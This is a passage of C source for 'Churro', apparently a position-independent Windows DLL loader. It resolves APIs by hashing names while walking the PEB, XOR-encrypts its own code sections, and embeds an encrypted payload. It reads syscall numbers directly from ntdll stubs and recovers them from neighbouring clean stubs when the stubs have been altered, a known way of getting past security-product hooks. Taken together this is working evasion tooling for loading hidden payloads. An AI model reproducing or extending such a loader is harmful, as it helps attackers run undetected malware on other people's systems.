//go:build ignore

/*
 * Churro's freestanding, in-process Windows DLL loader.
 *
 * ELF and COFF targets provide position-independent code; COFF also supplies
 * native 64-bit unwind records. Calls into Windows retain the Windows ABI
 * explicitly. No C runtime or imported functions are linked into this image.
 */
#include <stddef.h>
#include <stdint.h>

#if defined(__x86_64__)
#define WINCALL __attribute__((ms_abi))
#define ENTRY_ABI WINCALL
#define TARGET_MACHINE 0x8664
#define IS_64 1
#elif defined(__i386__)
#define WINCALL __attribute__((stdcall))
#define ENTRY_ABI __attribute__((cdecl, force_align_arg_pointer))
#define TARGET_MACHINE 0x014c
#define IS_64 0
#elif defined(__aarch64__)
#define WINCALL
#define ENTRY_ABI
#define TARGET_MACHINE 0xaa64
#define IS_64 1
#else
#error Unsupported architecture
#endif

typedef uint8_t u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;
typedef uintptr_t uptr;
typedef int32_t i32;
typedef int64_t i64;

enum {
  OK = 0, BAD_CONFIG = 1, BOOTSTRAP = 2, BAD_PE = 3, ALLOCATION = 4,
  RELOCATION = 5, IMPORTS = 6, PROTECTION = 7, UNWIND = 8, TLS = 9,
  DLL_INIT = 10, EXPORT = 11, COMPRESSION = 12
};
enum { PAGE_NOACCESS = 1, PAGE_READONLY = 2, PAGE_READWRITE = 4,
       PAGE_EXECUTE = 16, PAGE_EXECUTE_READ = 32,
       PAGE_EXECUTE_READWRITE = 64, PAGE_EXECUTE_WRITECOPY = 128, MEM_COMMIT = 0x1000,
       MEM_COMMIT_RESERVE = 0x3000,
       MEM_RELEASE = 0x8000, MAX_IMAGE = 0x20000000, MAX_MODULES = 4096,
       SECTION_ALL_ACCESS = 0x000f001f, SEC_IMAGE = 0x1000000, SEC_COMMIT = 0x8000000,
       GENERIC_READ = 0x80000000, SYNCHRONIZE = 0x100000, OPEN_EXISTING = 3,
       OBJ_CASE_INSENSITIVE = 0x40, FILE_NON_DIRECTORY_FILE = 0x40,
       FILE_SYNCHRONOUS_IO_NONALERT = 0x20, DECODER_SIZE = 4096,
       SYSCALL_COUNT = 9, SYSCALL_TABLE_LIMIT = 2048 };

struct config {
  u8 magic[8];
  u32 version, flags, packed_len, raw_len, export_rva, reserved;
  u64 hash_iv;
  u8 key[16], counter[16];
  u64 decode_len;
  u64 hashes[17];
  u8 path[260], reserved3[4];
};
_Static_assert(sizeof(struct config) == 480, "config layout");
#ifdef CHURRO_TEST
#define CONFIG_ATTRIBUTES
#define START_ATTRIBUTES
#define RESIDENT_ATTRIBUTES
#define GROUP_ATTRIBUTES(group)
#else
#define CONFIG_ATTRIBUTES __attribute__((section(".churro_config"), used, aligned(1)))
#if defined(_WIN32)
#define START_ATTRIBUTES __attribute__((section(".text"), used, visibility("hidden")))
#else
#define START_ATTRIBUTES __attribute__((section(".text.churro_start"), used, visibility("hidden")))
#endif
#define RESIDENT_ATTRIBUTES __attribute__((section(".text.churro_resident"), used, visibility("hidden"), noinline))
#define GROUP_ATTRIBUTES(group) __attribute__((section(".text.churro_" group), used, visibility("hidden"), noinline))
#endif
#define HASH_ATTRIBUTES GROUP_ATTRIBUTES("hash")
#define CIPHER_ATTRIBUTES GROUP_ATTRIBUTES("cipher")
#define DEPACK_ATTRIBUTES GROUP_ATTRIBUTES("depack")
#define MAIN_ATTRIBUTES GROUP_ATTRIBUTES("main")
#ifdef CHURRO_TEST
#define STATE_ATTRIBUTES
#else
#define STATE_ATTRIBUTES __attribute__((section(".data.churro_resident"), used, visibility("hidden")))
#endif

/* The linker symbols delimit complete, page-aligned encryption ranges. */
extern u8 churro_hash_start[], churro_hash_end[] __attribute__((visibility("hidden")));
extern u8 churro_cipher_start[], churro_cipher_end[] __attribute__((visibility("hidden")));
extern u8 churro_depack_start[], churro_depack_end[] __attribute__((visibility("hidden")));
extern u8 churro_main_start[], churro_main_end[] __attribute__((visibility("hidden")));
#ifdef CHURRO_TEST
u8 churro_hash_start[1], churro_hash_end[1];
u8 churro_cipher_start[1], churro_cipher_end[1];
u8 churro_depack_start[1], churro_depack_end[1];
u8 churro_main_start[1], churro_main_end[1];
#endif

/* volatile prevents the compiler from substituting unpatched initial values. */
static volatile struct config config CONFIG_ATTRIBUTES = {
      {'C','H','U','R','R','O','0','1'}, 2, 0, 0, 0, 0, 0,
      0, {0}, {0}, 0, {0}, {0}, {0}
    };
/* The linker defines an incomplete array immediately after config. Do not
 * derive this pointer by stepping past the fixed-size config C object: LLVM
 * can treat subsequent reads as out-of-bounds and delete the entire decoder. */
extern u8 churro_payload[] __attribute__((visibility("hidden")));

struct ansi_string { u16 length, capacity; char *buffer; };
struct unicode_string { u16 length, capacity; u16 *buffer; };
typedef i32 (WINCALL *ldr_load_fn)(u16 *, u32 *, struct unicode_string *, void **);
typedef i32 (WINCALL *ldr_proc_fn)(void *, struct ansi_string *, u32, void **);
typedef i32 (WINCALL *ldr_unload_fn)(void *);
typedef void *(WINCALL *alloc_fn)(void *, size_t, u32, u32);
typedef i32 (WINCALL *free_fn)(void *, size_t, u32);
typedef i32 (WINCALL *protect_fn)(void *, size_t, u32, u32 *);
typedef i32 (WINCALL *protect_native_fn)(void *, void **, size_t *, u32, u32 *);
typedef i32 (WINCALL *flush_fn)(void *, const void *, size_t);
typedef u8 (WINCALL *add_table_fn)(void *, u32, u64);
typedef u8 (WINCALL *delete_table_fn)(void *);
typedef i32 (WINCALL *create_section_fn)(void **, u32, void *, i64 *, u32, u32, void *);
typedef i32 (WINCALL *map_view_fn)(void *, void *, void **, uptr, size_t, void *, size_t *, u32, u32, u32);
typedef i32 (WINCALL *unmap_view_fn)(void *, void *);
typedef void *(WINCALL *create_file_fn)(const u16 *, u32, u32, void *, u32, u32, void *);
typedef i32 (WINCALL *close_fn)(void *);
typedef i32 (WINCALL *nt_alloc_fn)(void *, void **, uptr, size_t *, u32, u32);
typedef i32 (WINCALL *nt_free_fn)(void *, void **, size_t *, u32);
typedef i32 (WINCALL *nt_open_fn)(void **, u32, void *, void *, u32, u32);
typedef i32 (WINCALL *nt_close_fn)(void *);
typedef u8 (WINCALL *rtl_path_fn)(const u16 *, struct unicode_string *, u16 **, void *);
typedef u8 (WINCALL *rtl_free_heap_fn)(void *, u32, void *);
typedef i32 (WINCALL *dllmain_fn)(void *, u32, void *);
typedef void (WINCALL *tls_fn)(void *, u32, void *);
typedef void (ENTRY_ABI *export_fn)(void);

struct api {
  ldr_load_fn load;
  ldr_proc_fn proc;
  ldr_unload_fn unload;
  alloc_fn alloc;
  free_fn free;
  protect_fn protect;
  protect_native_fn protect_native;
  flush_fn flush;
  add_table_fn add_table;
  delete_table_fn delete_table;
  create_section_fn create_section;
  map_view_fn map_view;
  unmap_view_fn unmap_view;
  create_file_fn create_file;
  close_fn close;
  void *kernel_ref;
};

struct syscall_desc {
  u32 service_word;
  u32 trap_rva;
  u32 stub_format;
  u32 resolved;
};

struct syscall_desc churro_syscall_descs[SYSCALL_COUNT] STATE_ATTRIBUTES;
extern i32 WINCALL churro_sc_alloc(void *, void **, uptr, size_t *, u32, u32);
extern i32 WINCALL churro_sc_free(void *, void **, size_t *, u32);
extern i32 WINCALL churro_sc_protect(void *, void **, size_t *, u32, u32 *);
extern i32 WINCALL churro_sc_flush(void *, const void *, size_t);
extern i32 WINCALL churro_sc_open(void **, u32, void *, void *, u32, u32);
extern i32 WINCALL churro_sc_close(void *);
extern i32 WINCALL churro_sc_create_section(void **, u32, void *, i64 *, u32, u32, void *);
extern i32 WINCALL churro_sc_map_view(void *, void *, void **, uptr, size_t, void *, size_t *, u32, u32, u32);
extern i32 WINCALL churro_sc_unmap_view(void *, void *);
#ifdef CHURRO_TEST
static i32 WINCALL test_sc_alloc(void *a, void **b, uptr c, size_t *d, u32 e, u32 f) { (void)a;(void)b;(void)c;(void)d;(void)e;(void)f; return -1; }
static i32 WINCALL test_sc_free(void *a, void **b, size_t *c, u32 d) { (void)a;(void)b;(void)c;(void)d; return -1; }
static i32 WINCALL test_sc_protect(void *a, void **b, size_t *c, u32 d, u32 *e) { (void)a;(void)b;(void)c;(void)d;(void)e; return -1; }
static i32 WINCALL test_sc_flush(void *a, const void *b, size_t c) { (void)a;(void)b;(void)c; return -1; }
static i32 WINCALL test_sc_open(void **a, u32 b, void *c, void *d, u32 e, u32 f) { (void)a;(void)b;(void)c;(void)d;(void)e;(void)f; return -1; }
static i32 WINCALL test_sc_close(void *a) { (void)a; return -1; }
static i32 WINCALL test_sc_create(void **a, u32 b, void *c, i64 *d, u32 e, u32 f, void *g) { (void)a;(void)b;(void)c;(void)d;(void)e;(void)f;(void)g; return -1; }
static i32 WINCALL test_sc_map(void *a, void *b, void **c, uptr d, size_t e, void *f, size_t *g, u32 h, u32 i, u32 j) { (void)a;(void)b;(void)c;(void)d;(void)e;(void)f;(void)g;(void)h;(void)i;(void)j; return -1; }
static i32 WINCALL test_sc_unmap(void *a, void *b) { (void)a;(void)b; return -1; }
i32 WINCALL churro_sc_alloc(void *a, void **b, uptr c, size_t *d, u32 e, u32 f) { return test_sc_alloc(a,b,c,d,e,f); }
i32 WINCALL churro_sc_free(void *a, void **b, size_t *c, u32 d) { return test_sc_free(a,b,c,d); }
i32 WINCALL churro_sc_protect(void *a, void **b, size_t *c, u32 d, u32 *e) { return test_sc_protect(a,b,c,d,e); }
i32 WINCALL churro_sc_flush(void *a, const void *b, size_t c) { return test_sc_flush(a,b,c); }
i32 WINCALL churro_sc_open(void **a, u32 b, void *c, void *d, u32 e, u32 f) { return test_sc_open(a,b,c,d,e,f); }
i32 WINCALL churro_sc_close(void *a) { return test_sc_close(a); }
i32 WINCALL churro_sc_create_section(void **a, u32 b, void *c, i64 *d, u32 e, u32 f, void *g) { return test_sc_create(a,b,c,d,e,f,g); }
i32 WINCALL churro_sc_map_view(void *a, void *b, void **c, uptr d, size_t e, void *f, size_t *g, u32 h, u32 i, u32 j) { return test_sc_map(a,b,c,d,e,f,g,h,i,j); }
i32 WINCALL churro_sc_unmap_view(void *a, void *b) { return test_sc_unmap(a,b); }
#endif

/* Compilers can emit these calls even with -ffreestanding. */
void *memcpy(void *d, const void *s, size_t n) {
  u8 *dst = d; const u8 *src = s;
  for (size_t i = 0; i < n; ++i) dst[i] = src[i];
  return d;
}
void *memset(void *d, int c, size_t n) {
  u8 *dst = d;
  for (size_t i = 0; i < n; ++i) dst[i] = (u8)c;
  return d;
}

/* Active counts live outside every encrypted range. A zero key disables its
 * group independently, including when descriptor bit 5 is set. */
static volatile u32 section_active[4] STATE_ATTRIBUTES = {0, 0, 0, 0};
START_ATTRIBUTES u32 ENTRY_ABI churro_start(void);

#if !defined(CHURRO_TEST) && defined(__aarch64__)
/* LLVM may lower an escaped extern-array address through GOT. LLD relaxes
 * that to a literal LDR on ARM64, whose 64-bit absolute value is not PIC after
 * the raw blob is copied. Explicit ADR keeps every boundary PC-relative. */
#define SECTION_ADDRESS(variable, symbol) __asm__("adr %0, " #symbol : "=r"(variable))
#elif !defined(CHURRO_TEST) && defined(__i386__)
/* The corresponding 386 relaxation leaves an absolute pointer in a GOT slot.
 * GOTOFF instead materializes base + link-time RVA directly. */
#define SECTION_ADDRESS(variable, symbol) __asm__("leal " #symbol "@GOTOFF(%%ebx), %0" : "=r"(variable))
#elif !defined(CHURRO_TEST) && defined(__x86_64__)
#define SECTION_ADDRESS(variable, symbol) __asm__("leaq " #symbol "(%%rip), %0" : "=r"(variable))
#else
#define SECTION_ADDRESS(variable, symbol) (variable = symbol)
#endif

#ifdef CHURRO_TEST
#define TEST_BOUNDARY(name) u8 name[1]
TEST_BOUNDARY(churro_hash_start);
TEST_BOUNDARY(churro_hash_end);
TEST_BOUNDARY(churro_cipher_start);
TEST_BOUNDARY(churro_cipher_end);
TEST_BOUNDARY(churro_depack_start);
TEST_BOUNDARY(churro_depack_end);
TEST_BOUNDARY(churro_main_start);
TEST_BOUNDARY(churro_main_end);
TEST_BOUNDARY(churro_pdata_start);
TEST_BOUNDARY(churro_pdata_end);
#endif

static void section_bounds(u32 index, u8 **start, u8 **end) {
  switch (index) {
    case 0:
      SECTION_ADDRESS(*start, churro_hash_start); SECTION_ADDRESS(*end, churro_hash_end); break;
    case 1:
      SECTION_ADDRESS(*start, churro_cipher_start); SECTION_ADDRESS(*end, churro_cipher_end); break;
    case 2:
      SECTION_ADDRESS(*start, churro_depack_start); SECTION_ADDRESS(*end, churro_depack_end); break;
    default:
      SECTION_ADDRESS(*start, churro_main_start); SECTION_ADDRESS(*end, churro_main_end); break;
  }
}

static void cache_sync(u8 *start, u8 *end) {
#if defined(__aarch64__)
  uptr first = (uptr)start & ~(uptr)63, last = (uptr)end;
  for (uptr p = first; p < last; p += 64) __asm__ volatile("dc cvau, %0" :: "r"(p) : "memory");
  __asm__ volatile("dsb ish" ::: "memory");
  for (uptr p = first; p < last; p += 64) __asm__ volatile("ic ivau, %0" :: "r"(p) : "memory");
  __asm__ volatile("dsb ish; isb" ::: "memory");
#else
  (void)start; (void)end;
  __asm__ volatile("" ::: "memory");
#endif
}

static int section_protect(struct api *a, u8 *start, u8 *end, u32 protection) {
  if (!a || !a->protect) return 1;
  u32 old;
  u8 *loader = (u8 *)churro_start;
  size_t length = (size_t)config.decode_len;
  if (config.flags & 2) { loader -= DECODER_SIZE; length += DECODER_SIZE; }
  (void)start; (void)end;
  return a->protect(loader, length, protection, &old) != 0;
}

static int section_flush(struct api *a, u8 *start, u8 *end) {
  cache_sync(start, end);
  return !a || !a->flush ||
         a->flush((void *)(uptr)-1, start, (size_t)(end - start)) != 0;
}

static void section_xor(u8 *start, u8 *end, u8 key) {
  for (u8 *p = start; p < end; ++p) *p ^= key;
}

RESIDENT_ATTRIBUTES
static int section_enter(struct api *a, u32 index) {
  u8 key = config.reserved3[index];
  if (!(config.flags & 32) || !key) return 1;
  u8 *start, *end;
  section_bounds(index, &start, &end);
  if (section_active[index]) {
    if (section_active[index] == 0xffffffffu) return 0;
    if (!section_protect(a, start, end, PAGE_EXECUTE_READWRITE)) return 0;
    ++section_active[index];
    if (!section_protect(a, start, end, PAGE_EXECUTE_READ)) return 0;
    return 1;
  }
  if (!section_protect(a, start, end, PAGE_EXECUTE_READWRITE)) return 0;
  section_xor(start, end, key);
  /* Mark active before cache/protection operations so error cleanup knows the
   * bytes are plaintext even if one of those operations reports failure. */
  section_active[index] = 1;
  if (!section_flush(a, start, end)) return 0;
  return section_protect(a, start, end, PAGE_EXECUTE_READ);
}

RESIDENT_ATTRIBUTES
static int section_leave(struct api *a, u32 index) {
  u8 key = config.reserved3[index];
  if (!(config.flags & 32) || !key || !section_active[index]) return 1;
  u8 *start, *end;
  section_bounds(index, &start, &end);
  if (section_active[index] > 1) {
    if (!section_protect(a, start, end, PAGE_EXECUTE_READWRITE)) return 0;
    --section_active[index];
    if (!section_protect(a, start, end, PAGE_EXECUTE_READ)) return 0;
    return 1;
  }
  if (!section_protect(a, start, end, PAGE_EXECUTE_READWRITE)) return 0;
  section_xor(start, end, key);
  int ok = section_flush(a, start, end);
  section_active[index] = 0;
  if (!section_protect(a, start, end, PAGE_EXECUTE_READ)) ok = 0;
  return ok;
}

static int sections_reset(struct api *a) {
  int ok = 1;
  for (u32 i = 0; i < 4; ++i) {
    while (section_active[i]) {
      u32 before = section_active[i];
      if (!section_leave(a, i)) ok = 0;
      if (section_active[i] == before) {
        /* A failed RWX transition leaves plaintext but must not spin forever
         * while unwinding another loader error. */
        section_active[i] = 0;
      }
    }
  }
  return ok;
}

static u16 read16(const volatile void *p) {
  const volatile u8 *v = p; return (u16)v[0] | ((u16)v[1] << 8);
}
static u32 read32(const volatile void *p) {
  const volatile u8 *v = p;
  return (u32)v[0] | ((u32)v[1] << 8) | ((u32)v[2] << 16) | ((u32)v[3] << 24);
}
static u64 read64(const volatile void *p) {
  const volatile u8 *v = p; return (u64)read32(v) | ((u64)read32(v + 4) << 32);
}
static uptr readptr(const void *p) {
#if IS_64
  return (uptr)read64(p);
#else
  return (uptr)read32(p);
#endif
}
static void write32(void *p, u32 n) {
  u8 *v = p; for (u32 i = 0; i < 4; ++i) v[i] = (u8)(n >> (i * 8));
}
static void write64(void *p, u64 n) {
  u8 *v = p; write32(v, (u32)n); write32(v + 4, (u32)(n >> 32));
}
static void writeptr(void *p, uptr n) {
#if IS_64
  write64(p, n);
#else
  write32(p, n);
#endif
}
static int in_range(u32 off, u32 n, u32 size) { return off <= size && n <= size - off; }
static int string_len(const volatile u8 *b, u32 size, u32 off, u32 limit, u32 *length) {
  if (off >= size) return 0;
  for (u32 i = 0; i < limit && i < size - off; ++i) {
    if (!b[off + i]) { *length = i; return 1; }
  }
  return 0;
}
static u32 rotate_left(u32 v, u32 n) { return (v << n) | (v >> (32 - n)); }
static u32 rotate_right(u32 v, u32 n) { return (v >> n) | (v << (32 - n)); }
HASH_ATTRIBUTES
static u64 hash_cipher(const u8 *key, u64 input) {
  u32 k[4] = {read32(key), read32(key + 4), read32(key + 8), read32(key + 12)};
  u32 w0 = (u32)input, w1 = (u32)(input >> 32);
  for (u32 i = 0; i < 27; ++i) {
    w0 = (rotate_right(w0, 3) + w1) ^ k[0];
    w1 = rotate_left(w1, 13) ^ w0;
    u32 t = k[3];
    k[3] = (rotate_right(k[1], 3) + k[0]) ^ i;
    k[0] = rotate_left(k[0], 13) ^ k[3];
    k[1] = k[2]; k[2] = t;
  }
  return ((u64)w1 << 32) | w0;
}
HASH_ATTRIBUTES
static u64 name_hash(const u8 *name, int insensitive, u64 iv) {
  u8 block[16];
  u64 h = iv;
  u32 length = 0, pos = 0;
  for (;;) {
    u8 c = name[length];
    if (insensitive && c >= 'A' && c <= 'Z') c += 'a' - 'A';
    if (!c || length == 64) break;
    block[pos++] = c; ++length;
    if (pos == 16) { h ^= hash_cipher(block, h); pos = 0; }
  }
  for (u32 i = pos; i < 16; ++i) block[i] = 0;
  block[pos] = 0x80;
  if (pos >= 12) { h ^= hash_cipher(block, h); for (u32 i = 0; i < 16; ++i) block[i] = 0; }
  write32(block + 12, length * 8);
  return h ^ hash_cipher(block, h);
}

static void *get_peb(void) {
  void *p;
#if defined(__x86_64__)
  __asm__ volatile("movq %%gs:0x60,%0" : "=r"(p));
#elif defined(__i386__)
  __asm__ volatile("movl %%fs:0x30,%0" : "=r"(p));
#else
  /* Bind the platform register as an explicit input, without assigning to it.
   * The generator also reserves x18 in Zig's CPU feature set; -ffixed-x18
   * alone is overridden by Zig 0.17.1's default -reserve-x18 target feature. */
  register uptr teb __asm__("x18");
  __asm__ volatile("" : "=r"(teb));
  __asm__ volatile("ldr %0, [%1, #0x60]" : "=&r"(p) : "r"(teb) : "memory");
#endif
  return p;
}

/* Only used on trusted, already-loaded OS modules during bootstrapping. */
static int os_export_directory(u8 *base, u32 *size, u32 *rva, u32 *len) {
  if (read16(base) != 0x5a4d) return 0;
  u32 nt = read32(base + 0x3c);
  if (nt > 0x100000 || read32(base + nt) != 0x4550 || read16(base + nt + 4) != TARGET_MACHINE) return 0;
  u8 *opt = base + nt + 24;
  if (read16(opt) != (IS_64 ? 0x20b : 0x10b)) return 0;
  *size = read32(opt + 56);
  *rva = read32(opt + (IS_64 ? 112 : 96));
  *len = read32(opt + (IS_64 ? 116 : 100));
  return *rva && *len >= 40 && in_range(*rva, *len, *size);
}
HASH_ATTRIBUTES
static void *find_os_module(u64 wanted, u64 iv) {
  u8 *peb = get_peb();
  if (!peb) return 0;
  u8 *ldr = (u8 *)readptr(peb + (IS_64 ? 0x18 : 0x0c));
  if (!ldr) return 0;
  u8 *head = ldr + (IS_64 ? 0x20 : 0x14);
  u8 *node = (u8 *)readptr(head);
  for (u32 i = 0; node && node != head && i < 512; ++i) {
    u8 *base = (u8 *)readptr(node + (IS_64 ? 0x20 : 0x10));
    u32 size, rva, len, namelen;
    if (base && os_export_directory(base, &size, &rva, &len)) {
      u32 nrva = read32(base + rva + 12);
      if (string_len(base, size, nrva, 256, &namelen) &&
          name_hash(base + nrva, 1, iv) == wanted) return base;
    }
    node = (u8 *)readptr(node);
  }
  return 0;
}
HASH_ATTRIBUTES
static void *os_export(struct api *a, u8 *base, u64 wanted, u64 iv) {
  u32 size, rva, len;
  if (!os_export_directory(base, &size, &rva, &len)) return 0;
  const u8 *exp = base + rva;
  u32 funcs = read32(exp + 20), names = read32(exp + 24);
  u32 ft = read32(exp + 28), nt = read32(exp + 32), ot = read32(exp + 36);
  if (funcs > size / 4 || names > size / 4 ||
      !in_range(ft, funcs * 4, size) || !in_range(nt, names * 4, size) ||
      !in_range(ot, names * 2, size)) return 0;
  for (u32 i = 0; i < names; ++i) {
    u32 nrva = read32(base + nt + i * 4), namelen;
    if (!string_len(base, size, nrva, 65535, &namelen)) return 0;
    if (name_hash(base + nrva, 0, iv) != wanted) continue;
    u32 ordinal = read16(base + ot + i * 2);
    if (ordinal >= funcs) return 0;
    u32 address = read32(base + ft + ordinal * 4);
    if (!address || address >= size) return 0;
    if (address >= rva && address - rva < len) {
      if (!a || !a->proc) return 0;
      void *resolved = 0;
      if (a->proc(base, 0, read32(exp + 16) + ordinal, &resolved) < 0) return 0;
      return resolved;
    }
    return base + address;
  }
  return 0;
}

struct zw_entry {
  u32 rva, service_word, trap_rva, stub_format;
  u8 clean;
};
struct zw_table {
  u32 count;
  struct zw_entry entries[SYSCALL_TABLE_LIMIT];
};
static struct zw_table direct_zw_table STATE_ATTRIBUTES;

static int image_executable(u8 *base, u32 size, u32 rva) {
  u32 nt = read32(base + 0x3c), sections = read16(base + nt + 6);
  u32 optional = read16(base + nt + 20), offset = nt + 24 + optional;
  if (sections > 96 || offset < nt || !in_range(offset, sections * 40, size)) return 0;
  for (u32 i = 0; i < sections; ++i) {
    const u8 *s = base + offset + i * 40;
    u32 start = read32(s + 12), length = read32(s + 8), raw = read32(s + 16);
    if (raw > length) length = raw;
    if ((read32(s + 36) & 0x20000000u) && in_range(rva, 1, size) &&
        rva >= start && rva - start < length) return 1;
  }
  return 0;
}

static int decode_service(const u8 *p, u32 available, u32 arg_bytes, u32 *trap,
                          u32 *format, u32 *service_word) {
#if defined(__x86_64__)
  (void)arg_bytes;
  if (available < 10 || p[0] != 0x4c || p[1] != 0x8b || p[2] != 0xd1 || p[3] != 0xb8) return 0;
  u32 limit = available < 32 ? available : 32;
  for (u32 i = 8; i + 1 < limit; ++i) {
    if (p[i] == 0x0f && p[i + 1] == 0x05) {
      *trap = i; *format = 1; *service_word = read32(p + 4); return 1;
    }
  }
#elif defined(__i386__)
  if (available < 7 || p[0] != 0xb8) return 0;
  u32 limit = available < 40 ? available : 40;
  int transition = 0;
  for (u32 i = 5; i < limit; ++i) {
    if (i + 1 < limit && p[i] == 0xcd && p[i + 1] == 0x2e) { transition = 1; *trap = i; }
    if (i + 6 < limit && p[i] == 0x64 && p[i + 1] == 0xff && p[i + 2] == 0x15 &&
        read32(p + i + 3) == 0xc0) { transition = 1; *trap = i; }
    if (i >= 5 && i + 1 < limit && p[i - 5] == 0xba && p[i] == 0xff && p[i + 1] == 0xd2) {
      transition = 1; *trap = i;
    }
    if (transition && i + 2 < limit && p[i] == 0xc2 && (!arg_bytes || read16(p + i + 1) == arg_bytes)) {
      *format = 1; *service_word = read32(p + 1); return 1;
    }
  }
#else
  (void)arg_bytes;
  if (available < 8) return 0;
  u32 first = read32(p);
  if ((first & 0xffe0001fu) == 0xd4000001u && read32(p + 4) == 0xd65f03c0u) {
    *trap = 0; *format = 1; *service_word = (first >> 5) & 0xffff; return 1;
  }
  if (available >= 12 && read32(p + 4) == 0xd4000001u && read32(p + 8) == 0xd65f03c0u &&
      ((first & 0xff80001fu) == 0xd2800008u || (first & 0x7f80001fu) == 0x52800008u) &&
      ((first >> 21) & 3) == 0) {
    *trap = 4; *format = 2; *service_word = (first >> 5) & 0xffff; return 1;
  }
#endif
  return 0;
}

static int build_zw_table(u8 *base, struct zw_table *table) {
  u32 size, rva, len;
  if (!os_export_directory(base, &size, &rva, &len)) return 0;
  const u8 *exp = base + rva;
  u32 funcs = read32(exp + 20), names = read32(exp + 24);
  u32 ft = read32(exp + 28), nt = read32(exp + 32), ot = read32(exp + 36);
  if (!names || names > SYSCALL_TABLE_LIMIT * 4 || funcs > size / 4 || names > size / 4 ||
      !in_range(ft, funcs * 4, size) || !in_range(nt, names * 4, size) ||
      !in_range(ot, names * 2, size)) return 0;
  table->count = 0;
  for (u32 i = 0; i < names; ++i) {
    u32 nrva = read32(base + nt + i * 4), namelen;
    if (!string_len(base, size, nrva, 255, &namelen) || namelen < 3) return 0;
    const u8 *name = base + nrva;
    if (name[0] != 'Z' || name[1] != 'w') continue;
    u32 ordinal = read16(base + ot + i * 2);
    if (ordinal >= funcs) return 0;
    u32 address = read32(base + ft + ordinal * 4);
    if (!address || address >= size || (address >= rva && address - rva < len) ||
        !image_executable(base, size, address)) return 0;
    u32 pos = table->count;
    if (pos == SYSCALL_TABLE_LIMIT) return 0;
    while (pos && table->entries[pos - 1].rva > address) {
      table->entries[pos] = table->entries[pos - 1]; --pos;
    }
    if (pos && table->entries[pos - 1].rva == address) return 0;
    if (pos < table->count && table->entries[pos + 1].rva == address) return 0;
    table->entries[pos].rva = address;
    table->entries[pos].clean = 0;
    table->entries[pos].trap_rva = 0;
    table->entries[pos].stub_format = 0;
    ++table->count;
  }
  if (table->count < 16) return 0;
  for (u32 i = 0; i < table->count; ++i) {
    struct zw_entry *entry = &table->entries[i];
    u32 remaining = size - entry->rva;
    entry->clean = decode_service(base + entry->rva, remaining, 0, &entry->trap_rva,
                                  &entry->stub_format, &entry->service_word);
  }
  return 1;
}

static int estimate_service(const struct zw_entry *anchor, u32 anchor_pos, u32 target_pos,
                            u32 *service_word) {
  i64 delta = (i64)target_pos - (i64)anchor_pos;
#if defined(__i386__)
  i64 low = (i64)(anchor->service_word & 0xffff) + delta;
  if (low < 0 || low > 0xffff) return 0;
  *service_word = (anchor->service_word & 0xffff0000u) | (u32)low;
#else
  i64 value = (i64)anchor->service_word + delta;
  if (value < 0 || (u64)value > 0xffffffffu) return 0;
  *service_word = (u32)value;
#endif
  return 1;
}

static int merge_estimates(u32 first, u32 second, u32 *merged) {
#if defined(__i386__)
  if ((first & 0xffff) != (second & 0xffff)) return 0;
  *merged = (first & 0xffff) |
            (((first & 0xffff0000u) == (second & 0xffff0000u)) ? (first & 0xffff0000u) : 0);
#else
  if (first != second) return 0;
  *merged = first;
#endif
  return 1;
}

static int recover_service(const struct zw_table *table, u32 target, u32 *service_word,
                           u32 *trap, u32 *format) {
  u32 pos;
  for (pos = 0; pos < table->count && table->entries[pos].rva != target; ++pos) {}
  if (pos == table->count) return 0;
  i32 lower = -1, upper = -1;
  for (u32 i = 0; i < table->count; ++i) {
    if (!table->entries[i].clean) continue;
    if (i < pos) lower = (i32)i;
    if (i > pos) { upper = (i32)i; break; }
  }
  u32 low_word = 0, high_word = 0;
  int have_low = lower >= 0 && estimate_service(&table->entries[lower], (u32)lower, pos, &low_word);
  int have_high = upper >= 0 && estimate_service(&table->entries[upper], (u32)upper, pos, &high_word);
  u32 merged = 0;
  if (have_low && have_high && merge_estimates(low_word, high_word, &merged)) {
    *service_word = merged; *trap = table->entries[pos].trap_rva;
    *format = table->entries[pos].stub_format; return 1;
  }
  if (have_low && !have_high) {
    u32 second_word;
    int second = 0;
    for (i32 i = lower - 1; i >= 0; --i) if (table->entries[i].clean) {
      second = estimate_service(&table->entries[i], (u32)i, pos, &second_word); break;
    }
    if (second && merge_estimates(second_word, low_word, &merged)) {
      *service_word = merged; *trap = table->entries[pos].trap_rva;
      *format = table->entries[pos].stub_format; return 1;
    }
  }
  if (have_high && !have_low) {
    u32 second_word;
    int second = 0;
    for (u32 i = (u32)upper + 1; i < table->count; ++i) if (table->entries[i].clean) {
      second = estimate_service(&table->entries[i], i, pos, &second_word); break;
    }
    if (second && merge_estimates(second_word, high_word, &merged)) {
      *service_word = merged; *trap = table->entries[pos].trap_rva;
      *format = table->entries[pos].stub_format; return 1;
    }
  }
  if (lower < 0 && upper < 0) {
#if defined(__i386__)
    *service_word = pos;
#else
    *service_word = pos;
#endif
    *trap = 0; *format = 0; return 1;
  }
  return 0;
}

static const u8 syscall_hash_slots[SYSCALL_COUNT] = {5, 6, 16, 8, 14, 15, 11, 12, 13};
static const u16 syscall_arg_bytes[SYSCALL_COUNT] = {24, 16, 20, 12, 24, 4, 28, 40, 8};

static u32 resolve_services(u8 *base, struct syscall_desc *desc) {
  u32 size, export_rva, export_len, mask = 0;
  if (!os_export_directory(base, &size, &export_rva, &export_len)) return 0;
  for (u32 i = 0; i < SYSCALL_COUNT; ++i) {
    u8 *address = os_export(0, base, config.hashes[syscall_hash_slots[i]], config.hash_iv);
    if (!address || address < base || (u32)(address - base) >= size ||
        !image_executable(base, size, (u32)(address - base))) continue;
    u32 rva = (u32)(address - base), trap = 0, format = 0, word = 0;
    if (decode_service(address, size - rva, syscall_arg_bytes[i], &trap, &format, &word)) {
      desc[i].service_word = word; desc[i].trap_rva = rva + trap;
      desc[i].stub_format = format; desc[i].resolved = 1; mask |= 1u << i;
    }
  }
  if (!build_zw_table(base, &direct_zw_table)) return mask;
  for (u32 i = 0; i < SYSCALL_COUNT; ++i) {
    if (!desc[i].resolved) continue;
    u8 *address = os_export(0, base, config.hashes[syscall_hash_slots[i]], config.hash_iv);
    u32 rva = (u32)(address - base), word = 0, trap = 0, format = 0;
    if (recover_service(&direct_zw_table, rva, &word, &trap, &format)) {
      if (word != desc[i].service_word) {
        desc[i].service_word = word; desc[i].trap_rva = rva + trap; desc[i].stub_format = format;
      }
    } else {
      u32 pos;
      for (pos = 0; pos < direct_zw_table.count && direct_zw_table.entries[pos].rva != rva; ++pos) {}
      if (pos != direct_zw_table.count) { desc[i].resolved = 0; mask &= ~(1u << i); }
